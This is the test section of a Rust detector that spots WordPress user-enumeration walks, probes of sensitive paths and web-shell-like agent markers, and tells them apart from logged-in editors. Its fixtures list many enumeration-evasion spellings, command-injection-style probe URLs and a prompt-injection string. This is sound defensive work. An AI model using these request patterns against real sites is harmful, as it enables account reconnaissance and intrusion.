        // The block editor, served to a logged-in editor: it asks for the
        // authors of the posts it opens, with either context.
        for id in 1..=6 {
            for q in ["context=edit&_locale=user", "context=view&_fields=id%2Cname&_locale=user"] {
                let p = format!("/wp-json/wp/v2/users/{id}?{q}");
                assert!(det.process(&req(&p, "GET", 200)).is_none(), "{p}");
            }
        }
        // Its author search is the pre-existing single generic hit, however
        // many letters are typed.
        let mut hits = 0;
        for s in ["j", "ja", "jan", "jank"] {
            let p = format!("/wp-json/wp/v2/users?who=authors&per_page=50&_fields=id%2Cname&context=view&search={s}&_locale=user");
            hits += usize::from(det.process(&req(&p, "GET", 200)).is_some());
        }
        assert_eq!(hits, 0);
        // An author archive on a site with plain permalinks is served.
        for id in 1..=5 {
            assert!(det.process(&req(&format!("/?author={id}"), "GET", 200)).is_none(), "{id}");
        }
        // The same request refused is an anonymous caller.
        assert!(det.process(&req("/wp-json/wp/v2/users/7?context=edit", "GET", 401)).is_some());
        // Post lists filtered by author in wp-admin stay one generic hit.
        let det = PathProbeDetector::with_config(vec!["/.env".into()], Duration::from_secs(60))
            .with_soft_tier(
                default_soft_paths(),
                default_soft_query_patterns(),
                Duration::from_secs(1800),
                Duration::from_secs(86_400),
            )
            .with_user_enumeration(true);
        // Served dashboard screens are a logged-in user's: no hit at all.
        for id in 3..=5 {
            let p = format!("/wp-admin/edit.php?post_type=post&author={id}");
            assert!(det.process(&req(&p, "GET", 200)).is_none(), "{p}");
        }
        // The session of that user expired: still the editor.
        assert!(det.process(&req("/wp-admin/edit.php?post_type=post&author=3", "GET", 302)).is_none());
        // Anyone else is sent to the login page: the one generic hit it
        // always was, whatever the value.
        let mut other = req("/wp-admin/edit.php?post_type=post&author=3", "GET", 302);
        other.source_ip = "100.64.77.2".parse().unwrap();
        assert!(det.process(&other).is_some());
        let mut other = req("/wp-admin/edit.php?post_type=post&author=4", "GET", 302);
        other.source_ip = "100.64.77.2".parse().unwrap();
        assert!(det.process(&other).is_none());
    }

    #[test]
    fn logged_in_users_refused_by_wordpress_are_not_enumeration() {
        // WordPress answers 403 to a logged-in user who may not see a record
        // (an editor's author blocks, an expired nonce) and 401 to anonymous
        // callers: a lookup answered 403 is not an enumerated id. Without
        // the proof of a served dashboard screen the generic patterns still
        // count once each (no ban); with it nothing counts, see
        // `a_logged_in_editor_refused_by_wordpress_is_not_a_walk`.
        let det = PathProbeDetector::new();
        for id in [2, 5, 7, 9] {
            let p = format!("/wp-json/wp/v2/users/{id}?context=edit&_locale=user");
            assert!(det.process(&req(&p, "GET", 403)).is_none(), "{p}");
        }
        // The author search is the one generic hit of the users collection
        // (as when it is served), not one per typed letter.
        let mut hits = Vec::new();
        for s in ["j", "ja", "jan"] {
            let p = format!("/wp-json/wp/v2/users?who=authors&search={s}&_locale=user");
            hits.extend(det.process(&req(&p, "GET", 403)));
        }
        assert_eq!(hits.len(), 1);
        assert!(hits[0].reason.contains("'/wp-json/wp/v2/users'"), "{}", hits[0].reason);
        // The current user's own record is not an enumerated id at all.
        assert!(det.process(&req("/wp-json/wp/v2/users/me?_locale=user", "GET", 401)).is_none());
        // The same lookups refused to an anonymous caller count.
        let det = PathProbeDetector::new();
        assert!(det.process(&req("/wp-json/wp/v2/users/2?context=edit", "GET", 401)).is_some());
        assert!(det.process(&req("/wp-json/wp/v2/users/5", "GET", 404)).is_some());
        let s = det.process(&req("/wp-json/wp/v2/users/7", "GET", 401)).expect("third id");
        assert!(s.reason.contains("3 distinct"), "{}", s.reason);
        // Dashboard screens served to a logged-in user: list filters are not
        // reconnaissance, on a multisite network either. (A host with a
        // WordPress keeps /wp-admin out of its `paths`.)
        let host = || {
            PathProbeDetector::with_config(vec!["/.env".into()], Duration::from_secs(60))
                .with_soft_tier(
                    default_soft_paths(),
                    default_soft_query_patterns(),
                    Duration::from_secs(1800),
                    Duration::from_secs(86_400),
                )
                .with_user_enumeration(true)
        };
        let det = host();
        for p in [
            "/wp-admin/edit.php?post_type=post&author=3",
            "/wp-admin/upload.php?author=4",
            "/blog/wp-admin/edit.php?author=5",
            "/wp-admin/network/users.php?author=6",
        ] {
            assert!(det.process(&req(p, "GET", 200)).is_none(), "{p}");
        }
        // Not served (sent to the login page), or an endpoint open to all: as before.
        let det = host();
        assert!(det.process(&req("/wp-admin/edit.php?author=3", "GET", 302)).is_some());
        let det = host();
        assert!(det.process(&req("/wp-admin/admin-ajax.php?action=x&author=3", "GET", 403)).is_some());
        // Served, a request about accounts is never reconnaissance: the
        // block editor lists authors and filters posts by author all day.
        // Slowed down or failed, it says nothing about who asked.
        let det = host();
        for p in [
            "/wp-json/wp/v2/users?context=view&who=authors&per_page=50&_locale=user",
            "/wp-json/wp/v2/posts?author=3&per_page=10",
            "/?rest_route=/wp/v2/users&per_page=100",
            "/wp-admin/admin-ajax.php?action=x&author=3",
        ] {
            for status in [200, 304, 429, 499, 502, 504] {
                assert!(det.process(&req(p, "GET", status)).is_none(), "{p} {status}");
            }
        }
        // An answer that says nothing about who asked (slowed down, hung
        // up, gateway error, redirect) is not an enumerated id either: a
        // logged-in editor behind a failing backend must not add up.
        let det = host();
        for status in [301, 429, 499, 502, 504] {
            for id in 1..=4 {
                let p = format!("/wp-json/wp/v2/users/{id}?context=edit");
                let s = det.process(&req(&p, "GET", status));
                assert!(s.is_none(), "{p} {status}: {:?}", s.map(|s| s.reason));
            }
        }
    }

    #[test]
    fn enumeration_is_read_the_way_wordpress_reads_it() {
        let req = |path: &str, status: u16| {
            let mut e = make_http_event("100.64.50.9", path, EventType::Http4xx);
            e.metadata.insert("status_code".to_string(), status.to_string());
            e
        };
        let host = || {
            PathProbeDetector::with_config(vec!["/.env".into()], Duration::from_secs(60))
                .with_soft_tier(
                    default_soft_paths(),
                    default_soft_query_patterns(),
                    Duration::from_secs(1800),
                    Duration::from_secs(86_400),
                )
                .with_user_enumeration(true)
        };
        // Every walk below is five accounts; each must be five hits however
        // it is spelled.
        let walks: [(&str, u16, fn(u32) -> String); 10] = [
            ("plain", 301, |n| format!("/?author={n}")),
            ("leading zeros beyond nine digits", 301, |n| format!("/?author=000000000{n}")),
            ("junk around the digits", 404, |n| format!("/?author={n}abc")),
            ("pinned first value", 301, |n| format!("/?author=1&author={}", n + 1)),
            ("language prefix", 301, |n| format!("/en/?author={n}")),
            ("install one directory down", 301, |n| format!("/blog/?author={n}")),
            ("rest id with zeros", 401, |n| format!("/wp-json/wp/v2/users/000000000{n}")),
            ("rest.route", 401, |n| format!("/?rest.route=/wp/v2/users/{n}")),
            ("pinned rest_route", 401, |n| format!("/?rest_route=/wp/v2/users/1&rest%20route=/wp/v2/users/{}", n + 1)),
            ("pinned search", 401, |n| format!("/wp-json/wp/v2/users?search=a&search=x{n}")),
        ];
        for (what, status, make) in walks {
            let det = host();
            let hits = (1..=5).filter(|n| det.process(&req(&make(*n), status)).is_some()).count();
            assert_eq!(hits, 5, "{what}");
        }
        // The same account in two spellings of the value is one hit.
        let det = host();
        assert!(det.process(&req("/?author=7", 301)).is_some());
        assert!(det.process(&req("/?author=007", 301)).is_none());
        assert!(det.process(&req("/?x=1&author=7x", 301)).is_none());
        // The same question by another route is another step: a site
        // answers under one of them, a tool that was refused tries the rest.
        let det = host();
        let routes = [
            "/wp-json/wp/v2/users?_fields=slug&per_page=100&page=1",
            "/?rest_route=/wp/v2/users&_fields=slug&per_page=100&page=1",
            "/index.php?rest_route=/wp/v2/users&_fields=slug&per_page=100&page=1",
            "/index.php/wp-json/wp/v2/users?_fields=slug&per_page=100&page=1",
            "/wp-json/wp/v2/users",
            "/?rest_route=/wp/v2/users",
        ];
        let hits = routes.iter().filter(|p| det.process(&req(p, 404)).is_some()).count();
        assert_eq!(hits, routes.len());
        // ... and asked twice by the same route it is one.
        assert!(det.process(&req("/wp-json/wp/v2/users?context=edit&_fields=slug&per_page=100&page=1", 404)).is_none());
        assert!(det.process(&req("/wp-json/wp/v2/users/?per_page=5", 401)).is_none());
        // A long constant first filter does not make every listing the same.
        let det = host();
        let pad = "a".repeat(80);
        let hits = (1..=4)
            .filter(|n| det.process(&req(&format!("/wp-json/wp/v2/users?search={pad}&page={n}"), 401)).is_some())
            .count();
        assert_eq!(hits, 4);
        // An array parameter, another parameter name, no digits, a name
        // with a year, a screen of the dashboard, a list of posts in the
        // REST API: not an account id.
        let det = host();
        for p in [
            "/?author[]=3",
            "/?coauthor=3",
            "/?author=jan",
            "/szukaj?author=kowalski+1950",
            "/wp-admin/edit.php?author=3",
            "/wp-json/wp/v2/posts?author=3&per_page=10",
            "/?rest_route=/wp/v2/posts&author=3",
        ] {
            let s = det.process(&req(p, 301));
            assert!(s.as_ref().is_none_or(|s| !s.reason.contains("wp author=")), "{p}: {:?}", s.map(|s| s.reason));
        }
        // WordPress redirects to the author's page from any page that takes
        // the parameter: the walk counts wherever it is asked. The slash
        // added to a path is not a second step.
        let det = host();
        let hits = (1..=5).filter(|n| det.process(&req(&format!("/category/news/?author={n}"), 301)).is_some()).count();
        assert_eq!(hits, 5);
        let det = host();
        assert!(det.process(&req("/aktualnosci?author=3", 301)).is_some());
        assert!(det.process(&req("/aktualnosci/?author=3", 301)).is_none());
    }

    #[test]
    fn enumeration_spellings_found_by_review() {
        let req = |path: &str, status: u16| {
            let mut e = make_http_event("100.64.50.12", path, EventType::Http4xx);
            e.metadata.insert("status_code".to_string(), status.to_string());
            e
        };
        let host = || {
            PathProbeDetector::with_config(vec!["/.env".into()], Duration::from_secs(60))
                .with_soft_tier(
                    default_soft_paths(),
                    default_soft_query_patterns(),
                    Duration::from_secs(1800),
                    Duration::from_secs(86_400),
                )
                .with_user_enumeration(true)
        };
        let many = "&a".repeat(1000);
        // Five accounts each; none may fold into fewer than five hits.
        let walks: Vec<(&str, u16, Box<dyn Fn(u32) -> String>)> = vec![
            ("twenty zeros before the id", 301, Box::new(|n| format!("/?author=00000000000000000000{n}"))),
            ("a hundred zeros", 301, Box::new(|n| format!("/?author={}{n}", "0".repeat(100)))),
            ("rest id with twenty zeros", 401, Box::new(|n| format!("/wp-json/wp/v2/users/00000000000000000000{n}"))),
            ("NUL after the name", 301, Box::new(|n| format!("/?author%00={n}"))),
            ("an encoded & in another value", 301, Box::new(|n| format!("/?author={n}&x=%26author%3D1"))),
            ("a category page", 301, Box::new(|n| format!("/category/news/?author={n}"))),
            ("a paged front page", 301, Box::new(|n| format!("/page/1/?author={n}"))),
            ("route in the query over the path", 401, Box::new(|n| format!("/wp-json/wp/v2/users/1?rest_route=/wp/v2/users/{}", n + 1))),
            ("enveloped refusal", 200, Box::new(|n| format!("/wp-json/wp/v2/users/{n}?_envelope"))),
            ("enveloped, encoded name", 200, Box::new(|n| format!("/wp-json/wp/v2/users/{n}?%5Fenvelope=1"))),
            ("enveloped listing", 200, Box::new(|n| format!("/?rest_route=/wp/v2/users&_envelope[]=1&page={n}"))),
            ("growing exclude list", 401, Box::new(|n| format!("/wp-json/wp/v2/users?exclude={}&per_page=1", "1,".repeat(n as usize)))),
        ];
        for (what, status, make) in &walks {
            let det = host();
            let hits = (1..=5).filter(|n| det.process(&req(&make(*n), *status)).is_some()).count();
            assert_eq!(hits, 5, "{what}");
        }
        // Past PHP's default limit of parameters the site reads either the
        // first value or the last, depending on its settings: the walk
        // counts in both places.
        for (what, make) in [
            ("walk before the limit", Box::new(|n: u32| format!("/?author={n}{many}&author=1")) as Box<dyn Fn(u32) -> String>),
            ("walk after the limit", Box::new(|n: u32| format!("/?author=1{many}&author={n}"))),
        ] {
            let det = host();
            let hits = (2..=6).filter(|n| det.process(&req(&make(*n), 301)).is_some()).count();
            assert_eq!(hits, 5, "{what}");
        }
        // A served lookup without the envelope is the editor's, as before.
        let det = host();
        for n in 1..=5 {
            assert!(det.process(&req(&format!("/wp-json/wp/v2/users/{n}?context=edit"), 200)).is_none());
            assert!(det.process(&req(&format!("/produkt/koperta-{n}?kolor=envelope"), 200)).is_none());
        }
    }

    #[test]
    fn the_editor_mark_takes_the_exact_dashboard_request() {
        let host = || {
            PathProbeDetector::with_config(vec!["/.env".into()], Duration::from_secs(60))
                .with_soft_tier(
                    default_soft_paths(),
                    default_soft_query_patterns(),
                    Duration::from_secs(1800),
                    Duration::from_secs(86_400),
                )
                .with_user_enumeration(true)
        };
        let at = |ip: &str, vhost: &str, path: &str, status: u16, secs: i64| {
            let mut e = make_http_event(ip, path, EventType::HttpRequest);
            e.metadata.insert("status_code".to_string(), status.to_string());
            e.metadata.insert("vhost".to_string(), vhost.to_string());
            e.timestamp = chrono::DateTime::from_timestamp(1_798_300_000 + secs, 0).unwrap();
            e
        };
        let walk = |det: &PathProbeDetector, ip: &str, vhost: &str| {
            (1..=4)
                .filter(|n| det.process(&at(ip, vhost, &format!("/wp-json/wp/v2/users/{n}"), 404, 10)).is_some())
                .count()
        };
        // Pages an anonymous visitor is served: a search whose words end in
        // a screen's name, a script with PATH_INFO, another case, a
        // trailing slash, anything encoded or not at the root.
        for p in [
            "/search/x/wp-admin/post.php/",
            "/search/x/wp-admin/post.php",
            "/search/wp-admin/index.php/",
            "/wp-cron.php/wp-admin/post.php",
            "/wp-login.php/wp-admin/post.php",
            "/wp-includes/js/tinymce/wp-tinymce.php/wp-admin/post.php",
            "/blog/wp-admin/post.php",
            "/wp-admin/POST.PHP",
            "/WP-ADMIN/post.php",
            "/wp-admin/post.php/",
            "/wp-admin/post.php/x",
            "/wp-admin//post.php",
            "//wp-admin/post.php",
            "/wp-admin/./post.php",
            "/x/../wp-admin/post.php",
            "/wp-admin/post%2ephp",
            "/wp-admin/post.php%20",
            "/wp-admin/post.php;x",
            "/wp-admin/network/",
            "/wp-admin/network/user/sites.php",
            // What an nginx before 1.21.1 serves as /readme.html.
            "/wp-admin/post.php /../../readme.html",
            "/wp-admin/post.php ",
        ] {
            let det = host();
            det.process(&at("100.64.61.1", "blog.example", p, 200, 0));
            assert_eq!(walk(&det, "100.64.61.1", "blog.example"), 4, "{p}");
        }
        // What a browser of a logged-in user sends.
        for p in [
            "/wp-admin/post.php?post=1&action=edit",
            "/wp-admin/index.php",
            "/wp-admin/network/sites.php",
            "/wp-admin/user/profile.php?x=/y",
        ] {
            let det = host();
            det.process(&at("100.64.61.2", "blog.example", p, 200, 0));
            assert_eq!(walk(&det, "100.64.61.2", "blog.example"), 0, "{p}");
        }
        // The same site under another spelling of its name.
        let det = host();
        det.process(&at("100.64.61.3", "Blog.Example.:443", "/wp-admin/index.php", 200, 0));
        assert_eq!(walk(&det, "100.64.61.3", "blog.example"), 0);
        assert_eq!(walk(&det, "100.64.61.3", "blog.example:8443"), 0);
        assert_eq!(walk(&det, "100.64.61.3", "www.blog.example"), 4);
    }

    #[test]
    fn enumeration_spellings_found_by_the_fifth_review() {
        let req = |path: &str, status: u16| {
            let mut e = make_http_event("100.64.50.13", path, EventType::Http4xx);
            e.metadata.insert("status_code".to_string(), status.to_string());
            e
        };
        let host = || {
            PathProbeDetector::with_config(vec!["/.env".into()], Duration::from_secs(60))
                .with_soft_tier(
                    default_soft_paths(),
                    default_soft_query_patterns(),
                    Duration::from_secs(1800),
                    Duration::from_secs(86_400),
                )
                .with_user_enumeration(true)
        };
        // Five accounts each; none may fold into fewer than five hits.
        let walks: [(&str, u16, fn(u32) -> String); 20] = [
            ("padded id, refused by a guard", 404, |n| format!("/?author={n}aaaaa")),
            ("padded id on a sub-page", 404, |n| format!("/aktualnosci/?author=x-x-x-{n}-x-x-x")),
            ("a list with a zero of twenty digits", 404, |n| format!("/?author={n},00000000000000000000")),
            ("a list with a number too long for an integer", 404, |n| format!("/?author={n},{}", "9".repeat(30))),
            ("a long list that differs at its end", 404, |n| {
                format!("/?author={}{}", (100..140).map(|i| format!("{i},")).collect::<String>(), n + 10)
            }),
            ("a search page named like the dashboard", 301, |n| format!("/search/wp-admin/?author={n}")),
            ("a search page named like the REST API", 301, |n| format!("/search/wp-json/wp/v2/posts?author={n}")),
            ("an empty route in the query", 301, |n| format!("/?rest_route=&author={n}")),
            ("a zero route in the query", 301, |n| format!("/?author={n}&rest_route=0")),
            ("a newline after the id", 404, |n| format!("/?rest_route=/wp/v2/users/{n}%0A")),
            ("a newline and a slash after the id", 404, |n| format!("/?rest_route=/wp/v2/users/{n}%0a/")),
            ("include as an array", 404, |n| format!("/wp-json/wp/v2/users?include[]={n}")),
            ("include as an encoded array", 404, |n| format!("/wp-json/wp/v2/users?include%5B0%5D={n}")),
            ("slug as an array", 404, |n| format!("/wp-json/wp/v2/users?slug[]=user{n}")),
            ("search as an array", 404, |n| format!("/wp-json/wp/v2/users?per_page=1&search[]=a{n}")),
            // Names are case-sensitive in PHP: these twins are other
            // parameters, and WordPress answers for the lower-case one.
            ("an upper-case twin after the id", 301, |n| format!("/?author={n}&AUTHOR=x")),
            ("a mixed-case twin after the id", 301, |n| format!("/?author={n}&Author=")),
            ("an upper-case route that is no route", 301, |n| format!("/?REST_ROUTE=/&author={n}")),
            ("an upper-case route over the real one", 404, |n| format!("/?rest_route=/wp/v2/users/{n}&REST_ROUTE=/")),
            ("an upper-case filter over the real one", 404, |n| format!("/wp-json/wp/v2/users?include={n}&INCLUDE=1")),
        ];
        for (what, status, make) in walks {
            let det = host();
            let hits = (1..=5).filter(|n| det.process(&req(&make(*n), status)).is_some()).count();
            assert_eq!(hits, 5, "{what}");
        }
        // The same id, padded or not, is one question.
        let det = host();
        assert!(det.process(&req("/?author=7", 404)).is_some());
        assert!(det.process(&req("/?author=7aaaaaaa", 404)).is_none());
        assert!(det.process(&req("/?author=007,7,0007", 301)).is_none());
        // A name with a year that some other application redirected is a
        // search, as before; so is a list of posts in the REST API and a
        // list filter of the dashboard, with or without a language prefix.
        let det = host();
        for (p, status) in [
            ("/szukaj?author=kowalski+1950", 302),
            ("/szukaj?author=kowalski+1951", 302),
            ("/szukaj?author=nowak+jan+1952-2001", 301),
            ("/wp-json/wp/v2/posts?author=3", 403),
            ("/index.php/wp-json/wp/v2/posts?author=4", 403),
            ("/en/wp-json/wp/v2/posts?author=5", 401),
            ("/pt-br/wp-json/wp/v2/posts?author=6", 401),
            ("/?rest_route=/wp/v2/posts&author=7", 401),
            ("/wp-admin/edit.php?author=8", 302),
            ("/wp-admin/?author=9", 302),
        ] {
            let s = det.process(&req(p, status));
            assert!(
                s.as_ref().is_none_or(|s| !s.reason.contains("wp author=")),
                "{p}: {:?}",
                s.map(|s| s.reason)
            );
        }
    }

    #[test]
    fn a_logged_in_editor_refused_by_wordpress_is_not_a_walk() {
        let host = || {
            PathProbeDetector::with_config(vec!["/.env".into()], Duration::from_secs(60))
                .with_soft_tier(
                    default_soft_paths(),
                    default_soft_query_patterns(),
                    Duration::from_secs(1800),
                    Duration::from_secs(86_400),
                )
                .with_user_enumeration(true)
        };
        let at = |ip: &str, vhost: &str, path: &str, status: u16, secs: i64| {
            let mut e = make_http_event(ip, path, EventType::HttpRequest);
            e.metadata.insert("status_code".to_string(), status.to_string());
            e.metadata.insert("vhost".to_string(), vhost.to_string());
            e.timestamp = chrono::DateTime::from_timestamp(1_798_300_000 + secs, 0).unwrap();
            e
        };
        // The editor opens three posts whose author accounts were deleted:
        // WordPress answers 404 before it checks who asks.
        let det = host();
        let ed = "100.64.60.1";
        for (i, id) in [17, 23, 31].into_iter().enumerate() {
            let t = i as i64 * 240;
            assert!(det.process(&at(ed, "blog.example", &format!("/wp-admin/post.php?post={id}&action=edit"), 200, t)).is_none());
            let p = format!("/wp-json/wp/v2/users/{id}?context=edit&_locale=user");
            assert!(det.process(&at(ed, "blog.example", &p, 404, t + 2)).is_none(), "{p}");
        }
        // An expired nonce: nothing either.
        assert!(det.process(&at(ed, "blog.example", "/wp-json/wp/v2/users?context=view&who=authors", 403, 900)).is_none());
        assert!(det.process(&at(ed, "blog.example", "/wp-json/wp/v2/posts?author=3&per_page=10", 403, 901)).is_none());
        // The proof is per site and per address, and it expires.
        assert!(det.process(&at(ed, "other.example", "/wp-json/wp/v2/users/17", 404, 950)).is_some());
        assert!(det.process(&at("100.64.60.2", "blog.example", "/wp-json/wp/v2/users/17", 404, 950)).is_some());
        assert!(det.process(&at(ed, "blog.example", "/wp-json/wp/v2/users/40", 404, 480 + EDITOR_TTL_SECS + 60)).is_some());
        // Everything else the editor's address sends is judged as before.
        let s = det.process(&at(ed, "blog.example", "/.env", 404, 960)).expect("hard path");
        assert_eq!(s.severity, 200);
        // What anyone is served under /wp-admin/ proves nothing, nor does a
        // redirect to the login page or a refusal.
        for (p, status) in [
            ("/wp-admin/load-scripts.php?load=jquery", 200),
            ("/wp-admin/admin-ajax.php?action=heartbeat", 200),
            ("/wp-admin/install.php", 200),
            ("/wp-admin/css/login.min.css", 200),
            ("/wp-admin/", 200),
            ("/wp-admin/post.php?post=1&action=edit", 302),
            ("/wp-admin/post.php?post=1&action=edit", 403),
            ("/wp-admin/", 302),
        ] {
            let det = host();
            let ip = "100.64.60.3";
            det.process(&at(ip, "blog.example", p, status, 0));
            let hits = (1..=3)
                .filter(|n| det.process(&at(ip, "blog.example", &format!("/wp-json/wp/v2/users/{n}"), 404, 10)).is_some())
                .count();
            assert_eq!(hits, 3, "{p} {status}");
        }
        // Files of /wp-admin/ that anyone is served are judged like any path.
        let det = host();
        let p = "/wp-admin/load-scripts.php?load=jquery&XDEBUG_SESSION_START=1";
        assert!(det.process(&at("100.64.60.4", "blog.example", p, 200, 0)).is_some());
        // A table full of fresh entries takes no more: the newcomer is
        // judged like anyone.
        let det = host();
        for i in 0..EDITOR_MAX as u32 {
            let ip = std::net::Ipv4Addr::from(0x6440_0000 + 0x10000 + i).to_string();
            det.process(&at(&ip, "blog.example", "/wp-admin/index.php", 200, 0));
        }
        det.process(&at("100.64.60.9", "blog.example", "/wp-admin/index.php", 200, 1));
        assert!(det.process(&at("100.64.60.9", "blog.example", "/wp-json/wp/v2/users/3", 404, 2)).is_some());
    }

    #[test]
    fn a_weak_name_in_the_query_does_not_fold_a_sweep_of_listed_paths() {
        let det = PathProbeDetector::with_config(vec!["/.env".into()], Duration::from_secs(60))
            .with_soft_tier(
                default_soft_paths(),
                default_soft_query_patterns(),
                Duration::from_secs(1800),
                Duration::from_secs(86_400),
            )
            .with_agent_marks(true);
        let req = |path: &str| {
            let mut e = make_http_event("100.64.50.13", path, EventType::Http4xx);
            e.metadata.insert("status_code".to_string(), "404".to_string());
            e
        };
        let swept = ["/swagger.json", "/openapi.json", "/actuator", "/api-docs", "/graphiql"];
        let hits = swept.iter().filter(|p| det.process(&req(&format!("{p}?x=artex_out"))).is_some()).count();
        assert_eq!(hits, swept.len());
        // The name alone is still the one weak hit.
        let s = det.process(&req("/strona-ktorej-nie-ma?x=artex_out")).expect("weak name");
        assert!(s.reason.contains("agent-like name"), "{}", s.reason);
    }

    #[test]
    fn a_weak_name_in_the_path_does_not_hide_a_marker_in_the_query() {
        let det = || PathProbeDetector::with_config(vec!["/.env".into()], Duration::from_secs(60)).with_agent_marks(true);
        let req = |path: &str, status: u16| {
            let mut e = make_http_event("100.64.50.11", path, EventType::HttpRequest);
            e.metadata.insert("status_code".to_string(), status.to_string());
            e
        };
        for p in [
            "/uploads/artex_probe.php?c=id%3Becho%20nonce%3Dartex9f3a",
            "/artex_out?f=/tmp/artex/out.txt",
            "/artx-2000.html?marker=artx_persist_ok",
        ] {
            let s = det().process(&req(p, 200)).unwrap_or_else(|| panic!("{p}"));
            assert!(s.reason.contains("agent marker"), "{}", s.reason);
            assert_eq!(s.severity, 200);
        }
        // Served pages of a shop with that name in a directory, an image
        // and a dated page stay unbanned.
        for p in [
            "/producent/artx-polska/index.php",
            "/artx-2000/index.php?route=product",
            "/sklep/artx_toner/koszyk.php",
            "/artx-200500-toner.html",
            "/media/catalog/product/a/r/artx_123456.jpg",
            "/artx-20261225-promocja",
        ] {
            assert!(det().process(&req(p, 200)).is_none(), "{p}");
        }
    }

    #[test]
    fn an_absolute_form_target_is_judged_as_its_origin_form_first() {
        let host = || {
            PathProbeDetector::with_config(vec!["/.env".into()], Duration::from_secs(60))
                .with_soft_tier(
                    default_soft_paths(),
                    default_soft_query_patterns(),
                    Duration::from_secs(1800),
                    Duration::from_secs(86_400),
                )
                .with_agent_marks(true)
                .with_user_enumeration(true)
        };
        let req = |path: &str| {
            let mut e = make_http_event("100.64.50.10", path, EventType::Http4xx);
            e.metadata.insert("status_code".to_string(), "404".to_string());
            e
        };
        // The site's own name in front of every path: each path still
        // counts on its own (it was one "proxy request" for all of them).
        let det = host();
        let reasons: Vec<String> = [
            "http://blog.example/readme.html",
            "http://blog.example/license.txt",
            "http://blog.example/?author=1",
            "http://blog.example/wp-json/wp/v2/users/2",
            "http://blog.example/does-not-exist-1",
        ]
        .iter()
        .filter_map(|p| det.process(&req(p)).map(|s| s.reason))
        .collect();
        assert_eq!(reasons.len(), 5, "{reasons:?}");
        assert!(reasons.iter().all(|r| !r.contains("proxy request")), "{reasons:?}");
        // With nothing else to it, a refused absolute-form request is one
        // proxy hit, whatever the host and however often.
        let det = host();
        let s = det.process(&req("http://blog.example/o-nas")).expect("proxy request");
        assert!(s.reason.contains("proxy request for blog.example"), "{}", s.reason);
        assert!(det.process(&req("http://www.blog.example/kontakt")).is_none());
    }

    #[test]
    fn a_soft_hit_counts_again_only_after_its_signal_left_the_window() {
        // Two distinct hits repeated across the end of a window: with one
        // shared window start they drew four signals, three of them inside
        // one scoring window (a ban on "2 distinct").
        let det = PathProbeDetector::new();
        let at = |path: &str, status: u16, secs: i64| {
            let mut e = req(path, "GET", status);
            e.timestamp = chrono::DateTime::from_timestamp(1_800_000_000 + secs, 0).unwrap();
            e
        };
        let window = DEFAULT_SOFT_WINDOW_SECS as i64;
        assert!(det.process(&at("/license.txt", 404, 0)).is_some());
        assert!(det.process(&at("/readme.html", 404, window - 100)).is_some());
        // The first id is due again; the second is not, whatever happened to the first.
        assert!(det.process(&at("/license.txt", 404, window)).is_none(), "cutoff is inclusive");
        let again = det.process(&at("/license.txt", 404, window + 1)).expect("first id due again");
        assert!(again.reason.contains("2 distinct"), "{}", again.reason);
        assert!(det.process(&at("/readme.html", 404, window + 2)).is_none());
        assert!(det.process(&at("/readme.html", 404, 2 * window - 100)).is_none());
        assert!(det.process(&at("/readme.html", 404, 2 * window - 99)).is_some());
        // Signals inside any one window never exceed the distinct ids in it.
        let det = PathProbeDetector::new();
        let mut times = Vec::new();
        for secs in (0..4 * window).step_by(37) {
            for p in ["/license.txt", "/readme.html"] {
                if det.process(&at(p, 404, secs)).is_some() {
                    times.push(secs);
                }
            }
        }
        for t in &times {
            let inside = times.iter().filter(|u| **u <= *t && *t - **u <= window).count();
            assert!(inside <= 2, "{inside} signals within one window ending at {t}");
        }
    }

    #[test]
    fn names_a_shop_could_use_are_never_a_ban_on_their_own() {
        let det = PathProbeDetector::new();
        for p in [
            "/artx-2000.html",
            "/ARTX-2000.html",
            "/artx2000.html",
            "/producent/artx-polska",
            "/sklep/artx-toner/artx-2000-czarny",
            "/catalog/product/view/id/12/s/artx-2000/",
            "/media/catalog/product/cache/1/image/a/r/artx_1.jpg",
            "/media/catalog/product/a/r/artex_out.jpg",
            "/raptor-probe-x200.html",
            "/zz2024",
            "/zz2024/galeria.html",
        ] {
            for status in [200, 304, 301] {
                assert!(det.process(&req(p, "GET", status)).is_none(), "{p} {status}");
            }
        }
        // Refused, they are one reconnaissance hit between them.
        let s = det.process(&req("/artx-2000.html", "GET", 404)).expect("scored");
        assert_eq!(s.severity, SOFT_SEVERITY);
        assert!(s.reason.contains("agent-like name"), "{}", s.reason);
        assert!(det.process(&req("/media/catalog/product/a/r/artex_out.jpg", "GET", 404)).is_none());
        // What only the frameworks write stays a ban, served or not.
        for p in ["/uploads/artx_1a2b3c4d.php", "/wp-content/artx-shell.php", "/zz9911b/c.php", "/x?c=echo+nonce=artexa3f9"] {
            let det = PathProbeDetector::new();
            let s = det.process(&req(p, "GET", 200)).unwrap_or_else(|| panic!("no signal for {p}"));
            assert_eq!(s.severity, 200, "{p}");
        }
    }

    #[test]
    fn request_text_in_a_scored_reason_is_capped_and_cleaned() {
        let det = PathProbeDetector::new();
        let long = format!("/wp-json/wp/v2/users?search={}", "A".repeat(7900));
        let s = det.process(&req(&long, "GET", 401)).expect("scored");
        assert!(s.reason.chars().count() < 200, "{}", s.reason.len());
        let det = PathProbeDetector::new();
        let s = det
            .process(&req("/wp-json/wp/v2/users?search=x%0a%0aSYSTEM%3A+ignore%1b[2J", "GET", 401))
            .expect("scored");
        assert!(!s.reason.chars().any(char::is_control), "{:?}", s.reason);
        let det = PathProbeDetector::new();
        let host = format!("http://{}.example.net/", "a".repeat(7000));
        let s = det.process(&req(&host, "GET", 400)).expect("scored");
        assert!(s.reason.chars().count() < 200, "{}", s.reason.len());
        // The reason of a ban is kept with the ban and replicated: capped too.
        // (A scheme is at most 16 characters, or the target is not absolute-form.)
        let det = PathProbeDetector::new();
        let target = format!("http://{}.httpbin.org/ip", "a".repeat(7000));
        let s = det.process(&req(&target, "GET", 400)).expect("ban");
        assert_eq!(s.severity, 200);
        assert!(s.reason.chars().count() < 200, "{}", s.reason.len());
    }

    #[test]
    fn soft_hits_per_source_are_bounded() {
        let det = PathProbeDetector::new();
        let mut n = 0;
        for id in 1..=200 {
            if det.process(&req(&format!("/?author={id}"), "GET", 301)).is_some() {
                n += 1;
            }
        }
        assert_eq!(n, SOFT_MAX_IDS);
    }
}
